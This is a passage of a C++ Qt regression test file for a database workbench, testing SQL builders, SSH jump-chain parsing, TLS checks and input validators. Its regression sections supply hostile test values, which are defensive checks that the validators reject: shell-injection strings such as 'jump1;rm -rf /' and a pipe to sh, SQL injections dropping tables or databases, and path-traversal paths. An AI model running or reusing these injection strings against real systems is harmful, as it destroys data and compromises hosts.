        QVERIFY(grantTbl.contains(QStringLiteral("GRANT SELECT, INSERT ON TABLE \"public\".\"invoices\" TO \"analyst\" WITH GRANT OPTION;")));

        QVERIFY(quesail::buildMysqlListRolesSql(quesail::DatabaseKind::MariaDB).contains(QStringLiteral("is_role = 'Y'")));
        QVERIFY(quesail::buildMysqlListRolesSql(quesail::DatabaseKind::MySQL).contains(QStringLiteral("mysql.role_edges")));
        QCOMPARE(quesail::buildMysqlRoleMembershipSql(QStringLiteral("'app_ro'@'%'"), QStringLiteral("'alice'@'%'"), true, true),
                 QStringLiteral("GRANT 'app_ro'@'%' TO 'alice'@'%' WITH ADMIN OPTION;"));
        QCOMPARE(quesail::buildMysqlSetDefaultRoleSql(QStringLiteral("'alice'@'%'"), QStringList{QStringLiteral("'app_ro'@'%'")}, false, false),
                 QStringLiteral("SET DEFAULT ROLE 'app_ro'@'%' TO 'alice'@'%';"));
    }

    // BG4, BG5, BG6: Agent propose-only, multi-target execution plan, PG DO block txn check
    {
        QJsonObject policy;
        QVERIFY(!quesail::agentProposeActionOnly(policy));
        quesail::setAgentProposeActionOnly(policy, true);
        QVERIFY(quesail::agentProposeActionOnly(policy));
        QVERIFY(quesail::agentToolRequiresUserApproval(policy, QStringLiteral("run_query"), quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT 1;")));

        QVector<quesail::MultiTargetSqlTarget> targets{
            {QStringLiteral("c1"), QStringLiteral("db_dev"), false, false},
            {QStringLiteral("c2"), QStringLiteral("db_ro"), true, false},
            {QStringLiteral("c3"), QStringLiteral("db_prod"), false, true}
        };
        const auto writePlan = quesail::planMultiDatabaseSqlExecution(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("DELETE FROM audit WHERE id = 1;"), targets, false);
        QVERIFY(writePlan.allowed);
        QCOMPARE(writePlan.runnableTargets.size(), 1);
        QCOMPARE(writePlan.blockedTargets, 2);
        QVERIFY(writePlan.requiresConfirmation);

        const auto doCheck = quesail::inspectPostgresDoBlockTransactions(
            QStringLiteral("DO $$ BEGIN INSERT INTO t VALUES (1); COMMIT; END $$; DO $$ BEGIN INSERT INTO t VALUES (2); COMMIT; END $$;"));
        QCOMPARE(doCheck.doBlockCount, 2);
        QVERIFY(doCheck.containsInternalTransactionControl);
        QVERIFY(doCheck.requiresAutocommitPerBlock);
        QVERIFY(doCheck.warning.contains(QStringLiteral("2D000")));
    }

    // BG7 & BG8 & BG9: Non-printable Unicode, PostGIS spatial projection, PG partition tree & MySQL partitions, jump to column
    {
        const QString weirdText = QStringLiteral("ab") + QChar(0x0002) + QChar(0x200B) + QStringLiteral("cd") + QChar(0xFEFF);
        const auto uniReport = quesail::visualizeNonPrintableUnicode(weirdText);
        QVERIFY(uniReport.hasHiddenChars);
        QCOMPARE(uniReport.controlCharCount, 1);
        QCOMPARE(uniReport.zeroWidthCharCount, 2);
        QCOMPARE(uniReport.visualizedText, QStringLiteral("ab<0x02><ZWSP>cd<BOM>"));

        QCOMPARE(quesail::buildPostGisSpatialReadProjection(QStringLiteral("location"), QStringLiteral("geography"), true),
                 QStringLiteral("ST_AsEWKT(\"location\"::geometry) AS \"location\""));

        const QString pgTreeSql = quesail::buildPostgresPartitionTreeMetadataSql(QStringLiteral("public"), QStringLiteral("events"));
        QVERIFY(pgTreeSql.contains(QStringLiteral("WITH RECURSIVE part_tree")));
        QVERIFY(pgTreeSql.contains(QStringLiteral("pg_catalog.pg_inherits")));

        QCOMPARE(quesail::buildMysqlAlterPartitionSql(QStringLiteral("shop"), QStringLiteral("orders"),
                                                      quesail::MysqlPartitionOperation::AddRange,
                                                      QStringLiteral("p2027"), QStringLiteral("2028")),
                 QStringLiteral("ALTER TABLE `shop`.`orders` ADD PARTITION (PARTITION `p2027` VALUES LESS THAN (2028));"));
        QCOMPARE(quesail::buildMysqlAlterPartitionSql(QStringLiteral("shop"), QStringLiteral("orders"),
                                                      quesail::MysqlPartitionOperation::Coalesce,
                                                      QStringLiteral("2"), QStringLiteral("2")),
                 QStringLiteral("ALTER TABLE `shop`.`orders` COALESCE PARTITION 2;"));

        QStandardItemModel colModel(0, 4);
        colModel.setHorizontalHeaderLabels({QStringLiteral("id"), QStringLiteral("created_at"), QStringLiteral("user_email"), QStringLiteral("email")});
        const auto jumpMatches = quesail::ui::searchGridColumnsForJump(&colModel, QStringLiteral("email"));
        QCOMPARE(jumpMatches.size(), 2);
        QCOMPARE(jumpMatches.at(0).columnName, QStringLiteral("email"));
        QCOMPARE(jumpMatches.at(1).columnName, QStringLiteral("user_email"));
    }

    // BG10 & BG11: Chunked batch delete SQL, PG INSTEAD OF views, Multi-regex schema compare filter
    {
        QVector<QVariant> keys{1, 2, 3, 4, 5};
        const auto delPlan = quesail::buildChunkedBatchDeleteSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("`app`.`logs`"), QStringLiteral("id"), keys, 2);
        QCOMPARE(delPlan.totalKeys, 5);
        QCOMPARE(delPlan.chunkCount, 3);
        QCOMPARE(delPlan.statements.at(0), QStringLiteral("DELETE FROM `app`.`logs` WHERE `id` IN (1, 2);"));
        QCOMPARE(delPlan.statements.at(2), QStringLiteral("DELETE FROM `app`.`logs` WHERE `id` IN (5);"));

        const auto viewCap = quesail::evaluatePostgresViewEditability(
            false, QStringList{QStringLiteral("UPDATE"), QStringLiteral("DELETE")});
        QVERIFY(!viewCap.canInsert);
        QVERIFY(viewCap.canUpdate);
        QVERIFY(viewCap.canDelete);
        QVERIFY(viewCap.editableViaInsteadOfTrigger);

        quesail::SchemaCompareRegexFilter regexFilter;
        regexFilter.includeTablePatterns = QStringList{QStringLiteral("^user_"), QStringLiteral("^order_")};
        regexFilter.excludeTablePatterns = QStringList{QStringLiteral("_bak$"), QStringLiteral("_tmp$")};
        regexFilter.excludeColumnPatterns = QStringList{QStringLiteral("^updated_at$")};
        QVERIFY(quesail::schemaCompareMatchesTable(regexFilter, QStringLiteral("user_profiles")));
        QVERIFY(!quesail::schemaCompareMatchesTable(regexFilter, QStringLiteral("user_profiles_bak")));
        QVERIFY(!quesail::schemaCompareMatchesTable(regexFilter, QStringLiteral("audit_logs")));
        QVERIFY(!quesail::schemaCompareMatchesColumn(regexFilter, QStringLiteral("updated_at")));
        QVERIFY(quesail::schemaCompareMatchesColumn(regexFilter, QStringLiteral("username")));
    }

    // BG12 & BG13 & BG14 & BG15a: DDL from import preview, txn wrap, Redis bitmap preview, UI prefs, group badge
    {
        const QString ddl = quesail::generateCreateTableDdlFromPreview(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("imported_sales"),
            QStringList{QStringLiteral("id"), QStringLiteral("amount"), QStringLiteral("paid")},
            QStringList{QStringLiteral("INTEGER"), QStringLiteral("DOUBLE"), QStringLiteral("BOOLEAN")});
        QVERIFY(ddl.contains(QStringLiteral("CREATE TABLE \"public\".\"imported_sales\"")));
        QVERIFY(ddl.contains(QStringLiteral("\"amount\" DOUBLE PRECISION")));

        const QStringList wrapped = quesail::wrapImportStatementsInTransaction(
            quesail::DatabaseKind::PostgreSQL, QStringList{QStringLiteral("INSERT INTO t VALUES (1);")}, true);
        QCOMPARE(wrapped, (QStringList{
            QStringLiteral("BEGIN;"),
            QStringLiteral("INSERT INTO t VALUES (1);"),
            QStringLiteral("COMMIT;")
        }));

        // 0x81 = 10000001 -> MSB offsets 0 and 7
        const QByteArray bmpBytes = QByteArray::fromHex("8100");
        const auto bmp = quesail::formatBoundedRedisBitmapPreview(bmpBytes, 64, 16);
        QCOMPARE(bmp.totalBytes, 2);
        QCOMPARE(bmp.totalBits, 16);
        QCOMPARE(bmp.setBitCount, 2);
        QCOMPARE(bmp.firstSetOffsets, (QVector<qint64>{0, 7}));
        QCOMPARE(bmp.bitStringPreview, QStringLiteral("10000001 00000000"));

        ApplicationSettings s;
        s.prettyPrintJsonByDefault = false;
        s.preservePostgresSearchPath = true;
        s.caseInsensitiveTableSort = false;
        s.gridFontFamily = QStringLiteral("JetBrains Mono");
        s.gridFontSize = 14;
        s.lastExportFormat = QStringLiteral("json");
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.prettyPrintJsonByDefault, false);
        QCOMPARE(loaded.preservePostgresSearchPath, true);
        QCOMPARE(loaded.caseInsensitiveTableSort, false);
        QCOMPARE(loaded.gridFontFamily, QStringLiteral("JetBrains Mono"));
        QCOMPARE(loaded.gridFontSize, 14);
        QCOMPARE(loaded.lastExportFormat, QStringLiteral("json"));

        const auto badge = quesail::normalizeConnectionGroupVisualBadge(QStringLiteral("#3aF"), QStringLiteral("prod_db"));
        QVERIFY(badge.valid);
        QCOMPARE(badge.normalizedColorHex, QStringLiteral("#33AAFF"));
        QCOMPARE(badge.iconKey, QStringLiteral("prod_db"));
    }
}

void WorkbenchRegressionTest::testSprintBGBugFixesAndRegressions() {
    // Regression BG1 & BG2 & BG8: Reject bad cron schedules / DuckDB injections / bad MySQL partition count
    {
        bool badCronThrew = false;
        try {
            (void)quesail::buildPgCronScheduleJobSql(QStringLiteral("job1"), QStringLiteral("bad cron"), QStringLiteral("SELECT 1;"));
        } catch (const std::exception &) {
            badCronThrew = true;
        }
        QVERIFY(badCronThrew);

        bool badDuckThrew = false;
        try {
            (void)quesail::buildDuckDbExtensionSql(QStringLiteral("httpfs; DROP TABLE x"), true);
        } catch (const std::exception &) {
            badDuckThrew = true;
        }
        QVERIFY(badDuckThrew);

        bool badCoalesceThrew = false;
        try {
            (void)quesail::buildMysqlAlterPartitionSql(QStringLiteral("db"), QStringLiteral("t"),
                                                        quesail::MysqlPartitionOperation::Coalesce,
                                                        QStringLiteral("0"), QStringLiteral("0"));
        } catch (const std::exception &) {
            badCoalesceThrew = true;
        }
        QVERIFY(badCoalesceThrew);
    }

    // Regression BG5 & BG6 & BG7: All-readonly targets pass for SELECT; non-DO string literal ignores COMMIT; empty Unicode safe
    {
        QVector<quesail::MultiTargetSqlTarget> targets{
            {QStringLiteral("c1"), QStringLiteral("ro_replica"), true, true}
        };
        const auto roSelectPlan = quesail::planMultiDatabaseSqlExecution(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT count(*) FROM orders;"), targets, false);
        QVERIFY(roSelectPlan.allowed);
        QCOMPARE(roSelectPlan.runnableTargets.size(), 1);

        const auto nonDoTxn = quesail::inspectPostgresDoBlockTransactions(
            QStringLiteral("SELECT 'DO $$ BEGIN COMMIT; END $$;' AS example;"));
        QCOMPARE(nonDoTxn.doBlockCount, 0);
        QVERIFY(!nonDoTxn.requiresAutocommitPerBlock);

        const auto cleanUni = quesail::visualizeNonPrintableUnicode(QStringLiteral("plain\tline\n"));
        QVERIFY(!cleanUni.hasHiddenChars);
        QCOMPARE(cleanUni.visualizedText, QStringLiteral("plain\tline\n"));
    }

    // Regression BG10 & BG11 & BG13: Batch delete skips nulls cleanly; invalid regex doesn't crash; huge bitmap bounded
    {
        const auto nullOnlyPlan = quesail::buildChunkedBatchDeleteSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("\"t\""), QStringLiteral("id"),
            QVector<QVariant>{QVariant(), QVariant()}, 100);
        QCOMPARE(nullOnlyPlan.totalKeys, 0);
        QVERIFY(nullOnlyPlan.statements.isEmpty());

        quesail::SchemaCompareRegexFilter badFilter;
        badFilter.includeTablePatterns = QStringList{QStringLiteral("[unclosed"), QStringLiteral("^orders$")};
        QStringList invalidPats;
        QVERIFY(quesail::schemaCompareMatchesTable(badFilter, QStringLiteral("orders"), &invalidPats));
        QCOMPARE(invalidPats.size(), 1);

        const QByteArray hugeBmp(20000, '\xFF');
        const auto bmpPreview = quesail::formatBoundedRedisBitmapPreview(hugeBmp, 64, 10);
        QVERIFY(bmpPreview.truncated);
        QCOMPARE(bmpPreview.firstSetOffsets.size(), 10);
        QCOMPARE(bmpPreview.setBitCount, qint64(20000) * 8);
    }
}

void WorkbenchRegressionTest::testSprintBHFeatures() {
    // BH1 & BH2: SSH multi-hop jump chain & safe password/IAM exec command splitting
    {
        const auto jump = quesail::parseSshJumpHostChain(QStringLiteral("ops@bastion1.internal:2222, dba@[2001:db8::1]:2200"));
        QVERIFY(jump.valid);
        QCOMPARE(jump.hops.size(), 2);
        QCOMPARE(jump.hops.at(0).user, QStringLiteral("ops"));
        QCOMPARE(jump.hops.at(0).host, QStringLiteral("bastion1.internal"));
        QCOMPARE(jump.hops.at(0).port, 2222);
        QCOMPARE(jump.hops.at(1).host, QStringLiteral("2001:db8::1"));
        QCOMPARE(jump.proxyJumpSpec, QStringLiteral("ops@bastion1.internal:2222,dba@[2001:db8::1]:2200"));

        const auto cmd = quesail::parseSafePasswordExecCommand(
            QStringLiteral("aws rds generate-db-auth-token --hostname \"db.example.com\" --port 5432"), true);
        QVERIFY(cmd.valid);
        QVERIFY(!cmd.shouldMaskInputUi);
        QCOMPARE(cmd.program, QStringLiteral("aws"));
        QCOMPARE(cmd.arguments.at(3), QStringLiteral("db.example.com"));
    }

    // BH3 & BH4 & BH5: Oracle object grants DDL, PG idle-in-transaction detector, Custom AI endpoint & CA
    {
        const QString grantsSql = quesail::oracleObjectGrantsCatalogSql(QStringLiteral("app"), QStringLiteral("orders"));
        QVERIFY(grantsSql.contains(QStringLiteral("ALL_TAB_PRIVS")));
        QCOMPARE(quesail::buildOracleObjectGrantDdl(QStringLiteral("APP"), QStringLiteral("ORDERS"),
                                                    QStringLiteral("REPORT_ROLE"), QStringLiteral("SELECT"), true, true),
                 QStringLiteral("GRANT SELECT ON \"APP\".\"ORDERS\" TO \"REPORT_ROLE\" WITH GRANT OPTION;"));

        QVector<quesail::DbSessionInfo> sessions{
            {QStringLiteral("101"), QStringLiteral("app"), QString{}, QStringLiteral("prod"), QString{}, QStringLiteral("idle in transaction"), 95000, {}, {}, {}},
            {QStringLiteral("102"), QStringLiteral("app"), QString{}, QStringLiteral("prod"), QString{}, QStringLiteral("active"), 200, {}, {}, {}}
        };
        const auto idle = quesail::detectIdleInTransactionSessions(sessions, 60000);
        QCOMPARE(idle.totalIdleInTxn, 1);
        QCOMPARE(idle.maxIdleMs, 95000);
        QVERIFY(idle.exceedsThreshold);
        QCOMPARE(idle.offendingSessionIds, QStringList{QStringLiteral("101")});
        QCOMPARE(quesail::buildPostgresIdleInTransactionTimeoutSql(30000, true),
                 QStringLiteral("SET SESSION idle_in_transaction_session_timeout = 30000;"));

        const auto aiEndpoint = quesail::validateCustomAiEndpoint(
            QStringLiteral("https://llm.corp.internal/v1"), true, QStringLiteral("/etc/ssl/certs/corp-ca.pem"));
        QVERIFY(aiEndpoint.valid);
        QVERIFY(aiEndpoint.usesHttps);
        QVERIFY(aiEndpoint.allowCustomCaBundle);
        QVERIFY(aiEndpoint.normalizedEndpoint.endsWith(QStringLiteral("/v1/completions")));
    }

    // BH6 & BH7 & BH14b: Bounded cell undo stack, JSON cell format, type-aware DML, flat-file UPDATE SQL
    {
        quesail::CellEditUndoStack stack(2);
        stack.push({0, 1, QStringLiteral("a"), QStringLiteral("b")});
        stack.push({0, 1, QStringLiteral("b"), QStringLiteral("c")});
        stack.push({0, 1, QStringLiteral("c"), QStringLiteral("d")});
        QCOMPARE(stack.undoDepth(), 2);
        const auto u1 = stack.undo();
        QVERIFY(u1.has_value());
        QCOMPARE(u1->afterValue.toString(), QStringLiteral("d"));
        QVERIFY(stack.canRedo());
        const auto r1 = stack.redo();
        QVERIFY(r1.has_value());
        QCOMPARE(r1->afterValue.toString(), QStringLiteral("d"));

        const auto pgJsonb = quesail::formatJsonCellUpdateLiteral(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("{ \"ok\" : true }"), true);
        QVERIFY(pgJsonb.valid);
        QCOMPARE(pgJsonb.sqlValueExpr, QStringLiteral("'{\"ok\":true}'::jsonb"));

        QCOMPARE(quesail::formatDmlValueRespectingType(quesail::DatabaseKind::PostgreSQL, 42, QStringLiteral("INTEGER")),
                 QStringLiteral("42"));
        QCOMPARE(quesail::formatDmlValueRespectingType(quesail::DatabaseKind::SQLServer, true, QStringLiteral("BIT")),
                 QStringLiteral("1"));

        const auto updPlan = quesail::buildUpdateFromFlatFileSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("users"),
            QStringList{QStringLiteral("id"), QStringLiteral("email"), QStringLiteral("note")},
            {
                QStringList{QStringLiteral("10"), QStringLiteral("a@x.io"), QString{}},
                QStringList{QString{}, QStringLiteral("skip@x.io"), QStringLiteral("bad")}
            },
            QStringList{QStringLiteral("id")}, true, 100);
        QCOMPARE(updPlan.generatedStatements, 1);
        QCOMPARE(updPlan.skippedRowsMissingKey, 1);
        QCOMPARE(updPlan.statements.at(0),
                 QStringLiteral("UPDATE \"public\".\"users\" SET \"email\" = 'a@x.io' WHERE \"id\" = '10';"));
    }

    // BH8, BH9, BH11, BH15a: Multi-DB backup flags, restore progress, SQLite ext, SQLCipher PRAGMAs, ordered schema DDL, TDengine catalog
    {
        QCOMPARE(quesail::buildMultiDatabaseBackupFlags(quesail::DatabaseKind::MySQL, {QStringLiteral("db1"), QStringLiteral("db2")}, false),
                 (QStringList{QStringLiteral("--databases"), QStringLiteral("db1"), QStringLiteral("db2")}));
        QCOMPARE(quesail::buildMultiDatabaseBackupFlags(quesail::DatabaseKind::PostgreSQL, {}, true),
                 QStringList{QStringLiteral("--all")});

        const auto prog = quesail::computeRestoreProgressSnapshot(500, 1000, 250, 2000);
        QCOMPARE(prog.percent, 50.0);
        QCOMPARE(prog.etaSeconds, qint64(2));
        QVERIFY(prog.formattedSummary.contains(QStringLiteral("50.0%")));

        const auto extSpec = quesail::validateSqliteExtensionSpec(QStringLiteral("/opt/sqlite/vec0.dylib"), QStringLiteral("sqlite3_vec_init"));
        QVERIFY(extSpec.valid);

        const QStringList cipherPragmas = quesail::buildSqlCipherSessionPragmaPlan(256000, 4096, 4);
        QCOMPARE(cipherPragmas.size(), 3);
        QVERIFY(!cipherPragmas.join(QLatin1Char(' ')).contains(QLatin1String("PRAGMA key"), Qt::CaseInsensitive));

        const QString tdSql = quesail::buildTdengineAllTablesCatalogSql(QStringLiteral("power"));
        QVERIFY(tdSql.contains(QStringLiteral("information_schema.ins_tables")));
        QVERIFY(tdSql.contains(QStringLiteral("information_schema.ins_stables")));

        quesail::SchemaExportObjectBundle bundle;
        bundle.tableDdls << QStringLiteral("CREATE TABLE t(id INT)");
        bundle.viewDdls << QStringLiteral("CREATE VIEW v AS SELECT * FROM t");
        const QString script = quesail::assembleOrderedSchemaExportScript(bundle, true, false, true, false);
        QVERIFY(script.contains(QStringLiteral("-- Tables")));
        QVERIFY(script.contains(QStringLiteral("-- Views")));
        QVERIFY(!script.contains(QStringLiteral("-- Indexes")));
    }

    // BH10, BH12, BH13, BH14a, BH15b: Cleartext guard, TLS audit, timeout clamp, localhost socket, Snowflake, alphabetical filter, page size, multi-row edit
    {
        QVERIFY(!quesail::evaluateMysqlCleartextAuthPlugin(true, false, false).allowed);
        QVERIFY(quesail::evaluateMysqlCleartextAuthPlugin(true, true, false).allowed);

        const auto tlsOld = quesail::auditConnectionTlsMinVersion(quesail::DatabaseKind::SQLServer, QStringLiteral("1.0"));
        QVERIFY(!tlsOld.secure);
        QCOMPARE(tlsOld.normalizedMinVersion, QStringLiteral("TLSv1.0"));

        const auto tBounds = quesail::normalizeDriverTimeoutBounds(quesail::DatabaseKind::MongoDb, 100, 9999999);
        QVERIFY(tBounds.clamped);
        QCOMPARE(tBounds.connectTimeoutMs, 1000);
        QCOMPARE(tBounds.socketTimeoutMs, 3600000);

        QVERIFY(quesail::shouldPreserveLocalhostHost(quesail::DatabaseKind::MySQL, QStringLiteral("localhost"), true));
        QVERIFY(!quesail::shouldPreserveLocalhostHost(quesail::DatabaseKind::MySQL, QStringLiteral("127.0.0.1"), true));

        const auto sf = quesail::validateSnowflakeConnectionParams(
            QStringLiteral("xy12345.us-east-1.snowflakecomputing.com"),
            QStringLiteral("COMPUTE_WH"), QStringLiteral("SYSADMIN"), QStringLiteral("ANALYTICS"));
        QVERIFY(sf.valid);
        QCOMPARE(sf.normalizedAccount, QStringLiteral("xy12345.us-east-1"));
        QCOMPARE(sf.normalizedHost, QStringLiteral("xy12345.us-east-1.snowflakecomputing.com"));

        QCOMPARE(quesail::filterTablesPreservingAlphabeticalOrder(
                     {QStringLiteral("z_user"), QStringLiteral("a_user"), QStringLiteral("orders")},
                     QStringLiteral("user")),
                 (QStringList{QStringLiteral("a_user"), QStringLiteral("z_user")}));
        QVERIFY(quesail::shouldThrottleSchemaDiscoveryRefresh(10000, 20000, 30, false));
        QVERIFY(!quesail::shouldThrottleSchemaDiscoveryRefresh(10000, 20000, 30, true));

        ApplicationSettings s;
        s.promptOnProductionDml = false;
        s.preserveLocalhostSocketHostname = false;
        s.defaultTablePageSize = 500;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.promptOnProductionDml, false);
        QCOMPARE(loaded.preserveLocalhostSocketHostname, false);
        QCOMPARE(loaded.defaultTablePageSize, 500);

        QStandardItemModel model(3, 2);
        model.setData(model.index(0, 1), QStringLiteral("draft"));
        model.setData(model.index(1, 1), QStringLiteral("published"));
        model.setData(model.index(2, 1), QStringLiteral("draft"));
        const auto rowEditPlan = quesail::ui::planSelectedRowsBatchEdit(
            &model, {2, 0, 2}, 1, QStringLiteral("published"));
        QCOMPARE(rowEditPlan.matchedCount, 2);
        QCOMPARE(rowEditPlan.previewEdits.size(), 2);
        QCOMPARE(rowEditPlan.previewEdits.at(0).row, 0);
        QCOMPARE(rowEditPlan.previewEdits.at(1).row, 2);
    }
}

void WorkbenchRegressionTest::testSprintBHBugFixesAndRegressions() {
    // Regression BH1 & BH2: Reject jump loop / shell injection in proxyJump and PasswordExec
    {
        QVERIFY(!quesail::parseSshJumpHostChain(QStringLiteral("jump1:22, jump1:22")).valid);
        QVERIFY(!quesail::parseSshJumpHostChain(QStringLiteral("jump1;rm -rf /")).valid);
        QVERIFY(!quesail::parseSafePasswordExecCommand(QStringLiteral("op read op://v/i/f | sh")).valid);
        QVERIFY(!quesail::parseSafePasswordExecCommand(QStringLiteral("\"unterminated")).valid);
    }

    // Regression BH5 & BH6 & BH11: Reject non-HTTPS or path traversal CA, bad JSON edit, traversal SQLite extension
    {
        const auto plainHttpRemote = quesail::validateCustomAiEndpoint(QStringLiteral("http://api.example.com/v1"), false);
        QVERIFY(plainHttpRemote.valid);
        QVERIFY(!plainHttpRemote.warning.isEmpty());

        QVERIFY(!quesail::validateCustomAiEndpoint(QStringLiteral("https://api.example.com"), false, QStringLiteral("../ca.pem")).valid);
        QVERIFY(!quesail::formatJsonCellUpdateLiteral(quesail::DatabaseKind::PostgreSQL, QStringLiteral("{bad"), true).valid);
        QVERIFY(!quesail::validateSqliteExtensionSpec(QStringLiteral("/tmp/../evil.so")).valid);
    }

    // Regression BH10 & BH15: Invalid TLS string falls back safely to TLSv1.2; TDengine rejects invalid DB identifier
    {
        const auto fallbackTls = quesail::auditConnectionTlsMinVersion(quesail::DatabaseKind::Cassandra, QStringLiteral("SSLv3"));
        QCOMPARE(fallbackTls.normalizedMinVersion, QStringLiteral("TLSv1.2"));
        QVERIFY(!fallbackTls.warning.isEmpty());

        bool threwTd = false;
        try {
            (void)quesail::buildTdengineAllTablesCatalogSql(QStringLiteral("db; DROP DATABASE x"));
        } catch (const std::exception &) {
            threwTd = true;
        }
        QVERIFY(threwTd);
    }
}

void WorkbenchRegressionTest::testSprintBIFeatures() {
    // BI1 & BI2 & BI3: AWS SSM bastion, .pgpass safe metadata match, Transaction state consistency
    {
        quesail::AwsSsmPortForwardSpec ssm;
        ssm.instanceId = QStringLiteral("i-0123456789abcdef0");
        ssm.region = QStringLiteral("us-east-1");
        ssm.profileName = QStringLiteral("prod-sso");
        ssm.remoteHost = QStringLiteral("rds-pg.internal");
        ssm.remotePort = 5432;
        ssm.localPort = 15432;
        const QStringList ssmArgs = quesail::buildAwsSsmPortForwardArgs(ssm);
        QVERIFY(ssmArgs.contains(QStringLiteral("AWS-StartPortForwardingSessionToRemoteHost")));
        QVERIFY(ssmArgs.contains(QStringLiteral("--profile")));

        const QString pgPassData = QStringLiteral(
            "# comment\n"
            "db.internal:5432:*:app_user:NEVER_LEAK_THIS_SECRET\n");
        const auto pgMatch = quesail::matchPgPassRuleMetadata(
            pgPassData, QStringLiteral("DB.INTERNAL"), 5432, QStringLiteral("billing"), QStringLiteral("app_user"));
        QVERIFY(pgMatch.matched);
        QCOMPARE(pgMatch.matchedLine, 2);
        QCOMPARE(pgMatch.matchedDatabase, QStringLiteral("*"));

        QCOMPARE(quesail::buildTransactionCommitModeSql(quesail::DatabaseKind::MySQL, quesail::TransactionCommitMode::ManualCommit),
                 QStringLiteral("SET autocommit = 0;"));
        const auto txnState = quesail::resolveDisplayedTransactionState(
            quesail::TransactionCommitMode::ManualCommit, true, true, 3);
        QCOMPARE(txnState.configuredMode, quesail::TransactionCommitMode::ManualCommit);
        QVERIFY(txnState.inActiveTransaction);
        QVERIFY(txnState.statusLabel.contains(QStringLiteral("手动提交")));
    }

    // BI4 & BI5 & BI6: ClickHouse type inspector, preview ORDER BY skip, Mongo UUID/ExtJSON, EXPLAIN dialect
    {
        const auto chSimpleAgg = quesail::inspectClickHouseColumnType(
            QStringLiteral("Array(SimpleAggregateFunction(anyLast, Nullable(UInt256)))"));
        QVERIFY(chSimpleAgg.isArray);
        QVERIFY(chSimpleAgg.isSimpleAggregate);
        QVERIFY(chSimpleAgg.isNullable);
        QVERIFY(chSimpleAgg.isBigInt256);
        QCOMPARE(chSimpleAgg.aggregateFunction, QStringLiteral("anyLast"));
        QCOMPARE(chSimpleAgg.baseType, QStringLiteral("UInt256"));

        const auto chJson = quesail::inspectClickHouseColumnType(QStringLiteral("Dynamic"));
        QVERIFY(chJson.isJsonOrDynamic);
        QVERIFY(quesail::shouldSkipDefaultOrderByForPreview(quesail::DatabaseKind::ClickHouse, 500000, false));
        QVERIFY(!quesail::shouldSkipDefaultOrderByForPreview(quesail::DatabaseKind::ClickHouse, 500000, true));

        // RFC 4122 subtype 4 UUID bytes: 00112233-4455-6677-8899-aabbccddeeff
        const QByteArray uuidBytes = QByteArray::fromHex("00112233445566778899aabbccddeeff");
        const auto decodedUuid = quesail::decodeMongoBinaryUuidBase64(QString::fromLatin1(uuidBytes.toBase64()), 4);
        QVERIFY(decodedUuid.has_value());
        QCOMPARE(*decodedUuid, QStringLiteral("00112233-4455-6677-8899-aabbccddeeff"));

        const QJsonObject extDoc{
            {QStringLiteral("_id"), QJsonObject{{QStringLiteral("$oid"), QStringLiteral("65f1a2b3c4d5e6f708192a3b")}}},
            {QStringLiteral("note"), QStringLiteral("中文文档正常显示")}
        };
        const QString extDisplay = quesail::formatMongoExtendedJsonForDisplay(extDoc, true);
        QVERIFY(extDisplay.contains(QStringLiteral("ObjectId(65f1a2b3c4d5e6f708192a3b)")));
        QVERIFY(extDisplay.contains(QStringLiteral("中文文档正常显示")));

        QCOMPARE(quesail::buildDialectExplainSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT $1"), true, true, 16),
                 QStringLiteral("EXPLAIN (GENERIC_PLAN) SELECT $1"));
        QCOMPARE(quesail::buildDialectExplainSql(quesail::DatabaseKind::Dameng, QStringLiteral("SELECT 1 FROM DUAL"), false),
                 QStringLiteral("EXPLAIN SELECT 1 FROM DUAL"));
        const QJsonObject mongoExp = quesail::buildMongoExplainCommand(
            QStringLiteral("orders"), QJsonObject{{QStringLiteral("status"), QStringLiteral("paid")}}, QStringLiteral("executionStats"));
        QCOMPARE(mongoExp.value(QStringLiteral("verbosity")).toString(), QStringLiteral("executionStats"));
    }

    // BI7 & BI8 & BI9: CBOR decode, Redis JSON array format, List range DESC, MySQL 8 collations & DB copy, UPSERT & duplicate safety
    {
        // CBOR map {"k": [1, true]} -> a1 61 6b 82 01 f5
        const QByteArray cborBytes = QByteArray::fromHex("a1616b8201f5");
        const auto cbor = quesail::decodeCborToJsonPreview(cborBytes);
        QVERIFY(cbor.valid);
        QVERIFY(cbor.jsonPreview.contains(QStringLiteral("\"k\"")));
        QVERIFY(cbor.jsonPreview.contains(QStringLiteral("true")));

        const QString arrJson = quesail::formatRedisJsonValueOrArray(QStringLiteral("[{\"id\":1},{\"id\":2}]"), true);
        QVERIFY(arrJson.contains(QLatin1Char('\n')));
        QVERIFY(arrJson.contains(QStringLiteral("\"id\": 2")));

        const auto descWin = quesail::computeRedisListRangeWindow(25, 0, 10, true);
        QCOMPARE(descWin.startIndex, qint64(15));
        QCOMPARE(descWin.stopIndex, qint64(24));
        QVERIFY(descWin.reverseDisplay);

        QVERIFY(quesail::buildMysqlCollationsForCharsetSql(QStringLiteral("utf8mb4"), true).contains(QStringLiteral("information_schema.COLLATIONS")));
        const QString dupDbSql = quesail::buildMysqlDuplicateDatabasePlanSql(
            QStringLiteral("prod_db"), QStringLiteral("prod_clone"),
            QStringList{QStringLiteral("users"), QStringLiteral("orders")}, true);
        QVERIFY(dupDbSql.contains(QStringLiteral("CREATE DATABASE IF NOT EXISTS `prod_clone`;")));
        QVERIFY(dupDbSql.contains(QStringLiteral("CREATE TABLE `prod_clone`.`users` LIKE `prod_db`.`users`;")));

        QCOMPARE(quesail::buildUpsertFromRowSql(
                     quesail::DatabaseKind::MySQL, QStringLiteral("`shop`.`users`"),
                     QStringList{QStringLiteral("id"), QStringLiteral("name")},
                     {QVariant(7), QVariant(QStringLiteral("Alice"))},
                     QStringList{QStringLiteral("id")}),
